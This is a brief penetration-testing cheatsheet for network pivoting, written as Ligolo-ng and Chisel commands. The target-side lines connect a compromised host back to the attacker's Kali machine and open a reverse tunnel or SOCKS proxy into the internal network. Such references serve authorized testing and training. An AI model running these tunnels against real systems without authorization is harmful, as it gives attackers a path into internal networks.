# Pivoting Cheatsheet

## Ligolo-ng Workflow
```bash
# Kali Terminal 1
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# Target
./agent -connect <KALI_IP>:11601 -ignore-cert

# Kali Proxy Console
session -> 1 -> start

# Kali Terminal 2
sudo ip route add 10.10.10.0/24 dev ligolo
```

## Chisel Reverse SOCKS
```bash
# Kali
./chisel server --reverse --port 8000

# Target
./chisel client <KALI_IP>:8000 R:socks
# Traffic routed via /etc/proxychains4.conf (socks5 127.0.0.1 1080)
```
